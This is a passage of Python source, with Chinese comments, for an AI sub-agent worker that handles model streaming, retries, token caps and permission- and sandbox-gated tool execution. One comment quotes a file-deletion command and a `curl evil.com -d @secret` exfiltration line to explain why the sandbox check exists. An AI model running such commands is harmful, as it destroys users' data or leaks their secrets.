            if projected is messages and self._api_messages_cache is not None:
                api_messages = self._api_messages_cache
            else:
                api_messages = self._serialize_for_api(projected, config).messages
        else:
            self.__dict__.pop("_request_context", None)
        if api_messages is None:
            raise RuntimeError("上下文投影未生成子代理 API 消息")
        from . import runtime_audit

        if audit := getattr(runtime_audit.active_turn.get(), "audit", None):
            runtime_audit.project(audit, "send", messages, api_messages, tools, policy="subagent.request")
        materialized = self._materialize_for_send(api_messages)
        check_request_budget(materialized, tools, config, strict=project_request)

        def create_and_consume():
            """建流 + 消费流一体：SSE 读超时/断流发生在迭代期，只包住建流等于没重试。"""
            self._set_activity("waiting_model", "等待模型响应")
            stream = transport.create_stream(
                config,
                materialized,
                tools=tools,
                auth_headers=auth_headers or None,
                api_messages=materialized,
                client=get_client(control.reconnecting),
                cap_max_tokens=lambda m, v: self._cap_max_output_tokens(m, v, config),
            )
            try:
                return self._aggregate_events(stream)
            finally:
                # 重试会重建连接，旧流必须显式关闭，否则泄漏 socket
                close = getattr(stream, "close", None)
                if callable(close):
                    try:
                        close()
                    except Exception:
                        pass

        def on_retry(err, attempt, limit, wait_time):
            cause = network_cause(err)
            control.reconnecting = isinstance(cause, (httpx.TransportError, ConnectionError))
            remaining = control.remaining_retries(err, limit - attempt)
            self._notify_api_retry(err, attempt, attempt - 1 + remaining, wait_time)

        with RequestControl(lambda: self._is_cancelled).activate() as control:
            return create_api_call_with_retry(
                self._api_client,
                create_and_consume,
                max_retries=MAX_SENDS,
                retry_delay=5.0,
                cancel_check=control.cancelled,
                on_retry=on_retry,
            )

    def _notify_api_retry(self, err: Exception, attempt: int, max_retries: int, wait_time: float) -> None:
        """重试状态上报：进任务日志 + 推面板行，避免重试期面板只有计时器在动。"""
        msg = f"模型请求失败（{type(err).__name__}），第 {attempt}/{max_retries} 次重试，{wait_time:.0f}s 后继续"
        self._add_log("progress", msg)
        try:
            self.retry_status.emit(self.task_id, msg)
        except Exception as e:  # noqa: BLE001 - 信号失败不得影响重试
            logger.warning(f"[SubAgentWorker] 重试状态上报失败: {e}")

    def _aggregate_events(self, events) -> tuple:
        """StreamEvent 流 → (content, tool_calls, reasoning)（协议无关聚合）。

        工具调用差异：chat/completions 只发 begin + args 增量（参数靠累积），
        responses 还会发 done（完整参数）。这里两者都收：id 缺失时按 index 兜底，
        参数在结束时统一补齐，避免下游拿空 arguments 解析失败。
        """
        content_parts: List[str] = []
        reasoning_parts: List[str] = []
        tool_calls: List[Dict] = []
        by_id: Dict[str, Dict] = {}
        # 各调用独立累积，避免每个 delta 重拷已有参数，也不长期持有每个小字符串。
        argument_buffers: dict[str, io.StringIO] = {}
        index_to_id: Dict[Any, str] = {}
        last_usage = None

        def _ensure(tc_id: str, name: str = "") -> Dict:
            tc = by_id.get(tc_id)
            if tc is None:
                tc = {
                    "id": tc_id,
                    "type": "function",
                    "function": {"name": name or "", "arguments": ""},
                }
                by_id[tc_id] = tc
                tool_calls.append(tc)
            return tc

        # 每次重建网络流都有独立标识。旧请求的半截内容不会拼进重试结果。
        store = getattr(self, "thread_store", None)
        attempt = uuid.uuid4().hex if store is not None else ""
        for ev in events:
            if self._is_cancelled:
                logger.info("[SubAgentWorker] 流式聚合被取消")
                raise RuntimeError("cancelled")
            etype = getattr(ev, "type", "")
            if etype in ("content_delta", "reasoning_delta"):
                if ev.text:
                    self._set_activity("generating", "模型正在输出")
                    is_text = etype == "content_delta"
                    if store is not None:
                        field = "content" if is_text else "reasoning_content"
                        store.append_part(self.task_id, attempt, field, ev.text)
                    (content_parts if is_text else reasoning_parts).append(ev.text)
            elif etype == "tool_call_begin":
                self._set_activity("planning_tools", "模型正在准备工具调用")
                tc_id = ev.tool_call_id or ""
                if not tc_id:
                    tc_id = f"subagent_{len(tool_calls)}"
                if ev.index != -1:
                    index_to_id[ev.index] = tc_id
                tc = _ensure(tc_id, ev.name or "")
                if ev.name:
                    tc["function"]["name"] = ev.name
            elif etype == "tool_args_delta":
                tc_id = ev.tool_call_id or index_to_id.get(ev.index, "")
                if tc_id and ev.text:
                    buf = argument_buffers.get(tc_id)
                    if buf is None:
                        buf = argument_buffers[tc_id] = io.StringIO()
                        # 包括先收到完整参数、随后又收到增量的兼容网关。
                        buf.write(_ensure(tc_id)["function"]["arguments"])
                    buf.write(ev.text)
            elif etype == "tool_call_done":
                tc_id = ev.tool_call_id or index_to_id.get(ev.index, "")
                if tc_id:
                    tc = _ensure(tc_id, ev.name or "")
                    if ev.name:
                        tc["function"]["name"] = ev.name
                    if ev.arguments:
                        # Responses 的完整参数覆盖已收片段。空 done 保留已有内容。
                        argument_buffers.pop(tc_id, None)
                        tc["function"]["arguments"] = ev.arguments
            elif etype == "usage":
                if ev.usage:
                    self._record_usage(ev.usage)
                    last_usage = ev.usage

        events = getattr(self, "_session_events", None)
        if events and (reason := events.emit("usage", usage=last_usage, stats=None)):
            return reason, [], ""

        for tc in tool_calls:
            if (buf := argument_buffers.pop(tc["id"], None)) is not None:
                tc["function"]["arguments"] = buf.getvalue()
            if not tc["function"]["arguments"]:
                tc["function"]["arguments"] = "{}"
        # 无名工具调用无法执行，丢弃（与旧聚合器同口径）
        tool_calls = [tc for tc in tool_calls if tc["function"]["name"]]

        response_content = self._filter_thinking_content("".join(content_parts))
        reasoning_content = "".join(reasoning_parts)
        if not content_parts and not tool_calls and not reasoning_parts:
            logger.warning("[SubAgentWorker] 流式响应未产出内容、思考或工具调用")

        return response_content, tool_calls, reasoning_content

    def _record_usage(self, usage) -> None:
        """usage → token 用量记账与信号发射（transport 统一给 dict）。"""
        try:
            if isinstance(usage, dict):
                pt = usage.get("prompt_tokens", 0) or 0
                ct = usage.get("completion_tokens", 0) or 0
                tt = usage.get("total_tokens", 0) or 0
            else:
                pt = getattr(usage, "prompt_tokens", 0) or 0
                ct = getattr(usage, "completion_tokens", 0) or 0
                tt = getattr(usage, "total_tokens", 0) or 0
            if ctx := self.__dict__.get("_request_context"):
                ctx.prompt_tokens = pt
            self._total_prompt_tokens += pt
            self._total_completion_tokens += ct
            self._total_tokens += tt
            if tt > self._peak_total_tokens:
                self._peak_total_tokens = tt
            self.token_usage_updated.emit(self.task_id, pt, ct, tt)
        except Exception:
            pass

    def _cap_max_output_tokens(self, model: str, requested: int, llm_config: Dict = None) -> int:
        """
        计算 max_tokens 的合理上限。

        核心原则：
        - 用户明确设置的 max_tokens 应被尊重，provider 默认值不再作为硬上限
        - 仅对已知的模型特定限制做软提示（不强制截断）
        - 对于 write/edit 等工具调用场景，需要足够的输出 token
          来生成完整的 arguments JSON（含长 content）

        Args:
            model: 模型名称
            requested: 用户配置中请求的 max_tokens
            llm_config: LLM 配置字典（优先使用）

        Returns:
            合理的 max_tokens 值
        """
        try:
            requested_int = int(requested)
        except Exception:
            return requested

        config = llm_config if llm_config is not None else self.llm_config

        # 0. 模型真实输出上限优先（与 chat_worker._cap_max_output_tokens 同源同序，
        #    两处漏改 = 主对话与子智能体输出上限分叉）
        caps_max = get_caps_max_output_tokens(model, config)
        if caps_max is not None:
            return caps_max if requested_int <= 0 else min(requested_int, caps_max)

        profile = get_provider_profile(config)

        # 1. 如果用户没有设置或设置值 <= 0，使用 provider 默认值
        if requested_int <= 0:
            return int(profile.get("max_output_tokens", 8192))

        # 2. 获取绝对上限（防止用户设置极端值）
        #    插件声明的 absolute_limit 优先；两级都缺失时才用兜底常量
        absolute_limit = int(profile.get("absolute_limit") or ABSOLUTE_FALLBACK_CEILING)

        # 3. 针对特定模型系列的软限制（仅当用户设置值超出时才生效）
        family = profile.get("family", "")
        model_name = (model or "").lower()

        if family == "openai":
            if "gpt-4-turbo" in model_name:
                # GPT-4-Turbo 实际限制 4096，超出会报错
                if requested_int > 4096:
                    return 4096
        elif family == "anthropic":
            # Claude 系列上限一般为 8192
            pass
        elif family == "minimax":
            pass  # MiniMax 支持高输出

        # 4. 只做绝对上限保护（避免明显错误的极值）
        return min(requested_int, absolute_limit)

    def _delegation_identity(self):
        return str(getattr(self, "_task_session_id", "") or ""), self.task_id, self.agent_name

    def _delegate(self, tools):
        from ...registries.agent_runtime_registry import resolve_runtime

        sid, task, role = self._delegation_identity()
        backend = getattr(self.tool_executor, "_backend", None)
        get_session = getattr(backend, "get_current_session", None)
        session = get_session(sid) if sid and callable(get_session) else None
        driver = resolve_runtime(session)
        self._runtime_driver = driver
        self._runtime_temporary = session is None or bool(getattr(session, "is_temp", False))
        factory = getattr(driver, "delegate", None)
        if callable(factory):
            allowed = {t["function"]["name"] for t in tools or () if t.get("function", {}).get("name")}
            return factory(sid, task, role, allowed)
        return None

    def _delegation_scope(self, name, args):
        from types import SimpleNamespace
        from .runtime_audit import scope

        sid, _, _ = self._delegation_identity()
        return scope(SimpleNamespace(session_id=sid, tool_executor=self.tool_executor), args, name)

    def _authorize_child(self, grant, cid, name, args, before):
        lease = grant.approve(
            self._delegation_identity(), cid, name, before, self._delegation_scope(name, args)
        )
        if lease is None:
            return None

        def validate(target, params):
            return (
                not self._is_cancelled and self._delegation_identity() == grant.identity
                and grant.audit.validate(lease, name, self._delegation_scope(target, params))
            )
        return validate

    @_in_flight
    def _execute_tools(self, tool_calls: List[Dict]) -> tuple:
        """执行工具调用

        返回 (tool_results, hook_messages) 元组。
        - tool_results: 纯 role="tool" 消息列表，可安全 extend 到 assistant(tool_calls) 之后
        - hook_messages: PreToolUse/PostToolUse 的 role="user" 消息列表，
          应在所有 tool_results 被 extend 之后再 extend，避免插入 assistant(tool_calls)
          和 tool 消息之间导致 API 2013 错误

        同步工具 hook 写入本次调用的 hook_messages，不消费主会话队列。
        """
        if not tool_calls or not self.tool_executor:
            return [], []

        tool_results = []
        hook_messages = []
        from ...dependencies import tools_registry

        for tc in tool_calls:
            if not self._wait_if_paused():
                tool_results.append({"role": "tool", "tool_call_id": tc["id"], "content": "任务已停止，工具未执行"})
                continue
            self._set_activity("running_tools", f"正在执行 {tc.get('function', {}).get('name', '工具')}")
            resolved = tools_registry().resolve_forwarded_call(tc)
            if resolved is not tc:
                wrapper = tc["function"]["name"]
                outer = tc["function"]["arguments"]
                outer = json.loads(outer) if isinstance(outer, str) else outer
                policy = self._check_ui_tool_permission(wrapper, outer)
                if policy == "deny" or (policy == "ask" and not self._ask_permission(wrapper, outer)):
                    tool_results.append({"role": "tool", "tool_call_id": tc["id"], "content": "工具中转权限被拒绝"})
                    continue
                tc = resolved
            tool_name = tc["function"]["name"]
            arguments = tc["function"]["arguments"]

            if isinstance(arguments, str):
                try:
                    arguments = json.loads(arguments)
                except json.JSONDecodeError:
                    arguments = tool_call_parser.smart_parse_arguments(arguments, tool_name)
                    if arguments is not None:
                        tc["function"]["arguments"] = json.dumps(arguments).decode()

            tool_call_id = tc["id"]
            if not isinstance(arguments, dict):
                # 禁止把损坏的调用退化为无参执行，尤其是所有参数都有默认值的工具。
                message = "[参数错误] 工具未执行，请重新提交完整的 JSON 对象。"
                self._tool_call_count += 1
                self.tool_call_started.emit(self.task_id, tool_name, {})
                self.tool_result_received.emit(self.task_id, tool_name, message, False)
                self._add_log("tool_result", tool_name, {"result": message, "success": False})
                tool_results.append({
                    "role": "tool", "tool_call_id": tool_call_id, "name": tool_name,
                    "content": message, "success": False, "round_id": f"round_{id(tc)}",
                })
                continue

            # 交互式工具（UI 弹窗，metadata["interactive"]=True）：子智能体不执行
            try:
                from ...dependencies import tools_registry

                _interactive = tools_registry().is_interactive(tool_name)
            except Exception:
                _interactive = False
            if _interactive:
                return None, []

            grant = getattr(self, "_runtime_grant", None)
            before = ""
            if grant:
                before = self._delegation_scope(tool_name, arguments)
                if not grant.begin(self._delegation_identity(), tool_call_id, tool_name, before):
                    tool_results.append({
                        "role": "tool", "tool_call_id": tool_call_id, "name": tool_name, "success": False,
                        "content": "本子任务未获准使用该工具。"
                    })
                    continue

            # ★ EU-G1：沙箱判定（执行前）
            # 子智能体此前**只有工具开关一层门**（_check_ui_tool_permission），
            # 无沙箱判定 → 可执行 `rm D:/重要文件` 或 `curl evil.com -d @secret`
            # 而不触发沙箱审批，绕过主对话享有的全部 L1 防护。
            # 策略甲：confirm/deny **一律按拒绝**处理 —— 子智能体跨线程运行、
            # 无 UI 交互能力（不能弹审批卡），无人值守下不能"等用户点允许"。
            # 沙箱关闭（默认）时 sandbox_check_tool 早返回 ALLOW → 零行为变化。
            _sandbox_verdict = None
            try:
                from ...dependencies import sandbox

                _sandbox_verdict = sandbox.executor_sandbox_verdict(self.tool_executor, tool_name, arguments)
            except Exception as e:  # noqa: BLE001
                _sandbox_verdict = "deny"
                logger.warning(f"[SubAgent] 沙箱检查失败，已拒绝工具 {tool_name}: {e}")
            if _sandbox_verdict in ("deny", "confirm"):
                logger.info(f"[SubAgent] tool={tool_name} 被沙箱拦截（{_sandbox_verdict}），跳过执行")

            # ★ T24 方案 B：UI 工具权限检查（执行前）
            # UI 调整（ToolPermissionController）对子智能体结构性生效：
            # - deny：跳过执行，回填失败 ToolResult（保持 tool_call_id 与消息顺序）
            # - ask：跟随所属会话向 Leader 或原审批方请求一次授权，拒绝或超时回填失败
            _ui_permission = self._check_ui_tool_permission(tool_name, arguments)
            _ui_denied = False
            if _ui_permission == "ask" and _sandbox_verdict not in ("deny", "confirm"):
                _ui_denied = not self._ask_permission(tool_name, arguments)
                if _ui_denied:
                    logger.info(f"[SubAgent] 工具 {tool_name} 未通过审批（ask）")
            elif _ui_permission == "deny":
                _ui_denied = True
                logger.info(f"[SubAgent] 工具 {tool_name} 已被 UI 禁用（deny），跳过执行")
            if _sandbox_verdict in ("deny", "confirm"):
                _ui_denied = True

            self._tool_call_count += 1
            self.tool_call_started.emit(self.task_id, tool_name, arguments)
            self._add_log("tool_call", tool_name, {"args": arguments})
            # [T4-3] 已删除 `QCoreApplication.processEvents()`：子线程无 Qt 事件
            # 循环，该调用是纯空转。勿回加。

            # 工具执行也算活跃（避免 stall 检测器误杀）
            self._last_activity_time = time.time()

            deny = getattr(grant, "deny", None)
            if _ui_denied:
                if callable(deny):
                    deny(tool_call_id, tool_name, before)
                # 跳过执行，回填失败 ToolResult（保持 tool_call_id 与消息顺序）
                if _sandbox_verdict in ("deny", "confirm"):
                    # 沙箱拦截：明确告知原因 + 引导模型改走主对话（子智能体无审批 UI）
                    result = tools_results.ToolResult(
                        False,
                        error=(
                            f"工具 {tool_name} 被安全中心拦截（沙箱判定：{_sandbox_verdict}）。"
                            "子代理无法弹审批窗，请改为让主对话代为执行此操作，"
                            "或改用不触碰沙箱边界的替代方案。"
                        ),
                    )
                else:
                    result = tools_results.ToolResult(False, error=f"工具 {tool_name} 已被禁用或拒绝")
            else:
                if not self._wait_if_paused():
                    if callable(deny):
                        deny(tool_call_id, tool_name, before, "cancelled")
                    tool_results.append(
                        {"role": "tool", "tool_call_id": tool_call_id, "content": "任务已停止，工具未执行"}
                    )
                    continue
                if getattr(self, "thread_cwd", None) is not None and hasattr(self.tool_executor, "get_workdir"):
                    backend = getattr(self.tool_executor, "_backend", None)
                    session_id = str(getattr(self, "_task_session_id", "") or "")
                    get_workdir = getattr(backend, "get_session_workdir", None)
                    current_workdir = (
                        get_workdir(session_id)
                        if session_id and callable(get_workdir)
                        else self.tool_executor.get_workdir()
                    )
                    if str(current_workdir or "") != self.thread_cwd:
                        raise RuntimeError("子线程工作目录已切换，工具执行已停止")
                extra = {}
                if grant:
                    validator = self._authorize_child(grant, tool_call_id, tool_name, arguments, before)
                    if not validator:
                        if callable(deny):
                            deny(tool_call_id, tool_name, before)
                        tool_results.append({
                            "role": "tool", "tool_call_id": tool_call_id, "name": tool_name, "success": False,
                            "content": "子任务角色或工具目标发生变化，请重新请求授权。"
                        })
                        continue
                    extra["_runtime_target"] = validator
                # 工具结果与本次工具 hook 分开收集，不读父会话收件箱。
                result = self.tool_executor.execute(
                    tool_name,
                    arguments,
                    hook_messages=hook_messages,
                    hook_context={
                        **extra,
                        "parent_messenger": self.send_parent,
                        "session_id": str(getattr(self, "_task_session_id", "") or ""),
                        "current_role": "subagent",
                        "is_subagent_call": True,
                        "agent_name": self.agent_name,
                    },
                )
            result_content = str(result) if result else ""
            success = getattr(result, "success", True) if result else False

            self.tool_result_received.emit(self.task_id, tool_name, result_content, success)
            self._add_log("tool_result", tool_name, {"result": result_content, "success": success})
            # [T4-3] 已删除 `QCoreApplication.processEvents()`：子线程无 Qt 事件
            # 循环，该调用是纯空转。勿回加。

            raw_result = {
                "role": "tool",
                "tool_call_id": tool_call_id,
                "name": tool_name,
                "content": result_content,
                "arguments": arguments,
                "success": success,
                "round_id": f"round_{id(tc)}",
                "diff": getattr(result, "diff", None) if result else None,
                "anchors": getattr(result, "anchors", None) if result else None,
            }
            # 工具请求本轮收尾（插件通用契约 ToolResult.end_turn）：子智能体本轮
            # 不再发起下一轮 API 调用，直接拿已产出的文本收工。
            if getattr(result, "end_turn", False):
                self._end_turn_requested = True
            tool_results.append(raw_result)

        return tool_results, hook_messages

    def _check_ui_tool_permission(self, tool_name: str, arguments: dict = None) -> str:
        """UI 工具权限检查（T24 执行层唯一控制点）— 返回 "allow" / "deny" / "ask"。

        优先级（对齐产品指示）：
        a) UI controller toggles：用户显式关闭的工具（toggles False）→ UI 为准
           （behavior=deny → deny；ask → 弹窗询问），覆盖模板 allow
        b) UI 开启/默认（toggles True）→ 模板 PermissionResolver 判定：
           模板 deny → 执行层拦截（返回 deny，schema 已静态化不再移除）
           模板 allow/ask → 执行（子智能体无模板 ask 弹窗机制，视为允许）
        c) 团队工具无条件放行

        check_name 归一化（mcp__server__tool → tool）；无 controller（API 模式）
        回退 Settings.tool_toggles。
        """
        from ...dependencies import tools_registry

        registry = tools_registry()
        from ...dependencies import tool_names

        definition = registry.get(tool_names.ToolNameMapper.to_native(tool_name))
        if definition and definition.group in {"子代理", "子智能体"}:
            return "deny"
        if tool_name in registry.team_only_tools():
            return "allow"
        check_name = tool_name
        if tool_name.startswith("mcp__"):
            parts = tool_name.split("__", 2)
            check_name = parts[2] if len(parts) > 2 else tool_name

        controller = None
        backend = getattr(self.tool_executor, "_backend", None) if self.tool_executor else None
        session_role = ""
        sid = str(getattr(self, "_task_session_id", "") or "")
        if backend is not None:
            controller = getattr(backend, "tool_permission_controller", None)
            try:
                sess = backend.get_current_session(sid) if sid else None
                if sess is not None:
                    from ...dependencies import tools_team_members

                    session_role = str(tools_team_members.session_agent(sess) or "")
            except Exception:
                session_role = ""

        policies: Dict[str, str] = {}
        use_controller_layer = False
        if controller is not None:
            active_agent = str(controller.get_active_agent_name() or "")
            if session_role:
                use_controller_layer = (not active_agent) or active_agent == session_role
            else:
                # 普通会话：仅当子代理所属任务会话即窗口当前绑定会话时，active 层才代表它
                try:
                    bound = str(getattr(backend, "_ui_session_id", "") or "")
                    use_controller_layer = (not active_agent) or (bool(sid) and sid == bound)
                except Exception:
                    use_controller_layer = not active_agent
            if use_controller_layer:
                toggles = controller.get_toggles()
                behavior = controller.get_behavior()
            else:
                toggles = controller.get_user_toggles()
                behavior = controller.get_user_behavior()
                policies = controller.get_user_tool_policies()
        else:
            from ...dependencies import base_settings

            settings = base_settings()
            toggles = dict(settings.tool_toggles.value)
            behavior = settings.tool_off_behavior.value
            policies = dict(settings.tool_permission_policy.value)

        is_enabled = toggles.get(check_name, True)
        if not is_enabled:
            # per-tool 关闭策略优先，缺失回退全局 behavior（与 UI 引擎 _check_tool_permission 同口径）
            from ...dependencies import tool_permission_controller

            return tool_permission_controller.resolve_tool_off_policy(
                check_name,
                controller if use_controller_layer else None,
                policies,
                behavior,
            )

        # ★ T28：UI 显式开启（用户调整过该工具）→ UI 为准，放行（覆盖模板 deny）
        # 本地同名工具的显式开启不能代替 MCP 工具的角色授权。
        if (
            controller is not None
            and use_controller_layer
            and check_name == tool_name
            and controller.is_user_modified(check_name)
        ):
            return "allow"

        # 未调整（默认开启）→ 模板 PermissionResolver（模板 deny 执行层拦截）
        try:
            agent = self.agent_manager.get_agent(self.agent_name) if self.agent_manager else None
            if agent is not None:
                from ..conversation.agent import PermissionResolver

                resolver = PermissionResolver(agent.permission, {}, agent.tools)
                # 权限参数适配（与 UI 引擎/AGENT_CONFIG 同口径）：
                # bash 用 command、read 用 filePath...（registry metadata 驱动）
                try:
                    mode, arg = tools_registry().permission_resolve_args(tool_name, arguments or {})
                except Exception:
                    mode, arg = "plain", ""
                if mode == "task":
                    check_result = resolver.resolve_task(arg)
                elif arg:
                    check_result = resolver.resolve(tool_name, arg)
                else:
                    check_result = resolver.resolve(tool_name)
                if check_result == "ask" and tool_name.startswith("mcp__"):
                    return "ask"
                if check_result == "deny":
                    return "deny"
        except Exception as e:
            logger.debug(f"[SubAgent] 模板权限解析失败，放行: {e}")
        return "allow"

    def _ask_permission(self, tool_name: str, arguments: dict, timeout: float = 30.0) -> bool:
        """成员的子任务沿用所属团队的 Leader，其他会话由原审批方答复，超时拒绝。"""
        from .team_review import review_member_tool

        review = review_member_tool(
            self.tool_executor, str(getattr(self, "_task_session_id", "") or ""), tool_name, arguments,
            cancelled=lambda: self._is_cancelled, deadline=time.monotonic() + timeout,
        )
        if review is not None:
            return review[0] and not self._is_cancelled

        self._permission_event.clear()
        self._permission_allow = False
        self._permission_answered = False
        try:
            self.permission_requested.emit(self.task_id, tool_name, arguments)
        except Exception as e:
            logger.warning(f"[SubAgent] permission_requested emit failed: {e}")
            return False
        self._permission_event.wait(timeout)
        return self._permission_allow

    def respond_permission(self, allow: bool):
        """主线程响应权限询问结果（ask 分支继续执行/拒绝）。"""
        self._permission_allow = bool(allow)
        self._permission_answered = True
        self._permission_event.set()


class ExternalSubAgentExecutor(SubAgentExecutor):
    """插件实现 execute_turn；宿主负责线程、检查点、收件箱与终态通知。"""

    def __init__(self, *, executor_spec: dict, **kwargs):
        super().__init__(**kwargs)
        self.executor_spec = executor_spec

    @property
    def cancelled(self) -> bool:
        """适配器等待外部进程期间可据此发送取消请求并回收资源。"""
        return self._is_cancelled

    def execute_turn(self, messages: List[Dict], model: str) -> str:
        """在工作线程执行外部对话，返回最终文本，协议失败时抛出异常。"""
        raise NotImplementedError

    def _execute_agent_loop(self, messages: List[Dict], tools: List[Dict], llm_config: Dict) -> str:
        if not self._wait_if_paused():
            return ""
        history = messages.copy()
        if self.thread_store is not None:
            self.thread_store.checkpoint(self.task_id, history)
            self._consume_thread_input(history)
        with self._in_flight_phase():
            result = self.execute_turn(history, llm_config.get("model") or "")
        if not isinstance(result, str):
            raise TypeError("外部执行器须返回文本")
        result = visible_reply(result)
        if self.thread_store is not None and not self.cancelled:
            self.thread_store.checkpoint(self.task_id, [*history, {"role": "assistant", "content": result}])
        return result
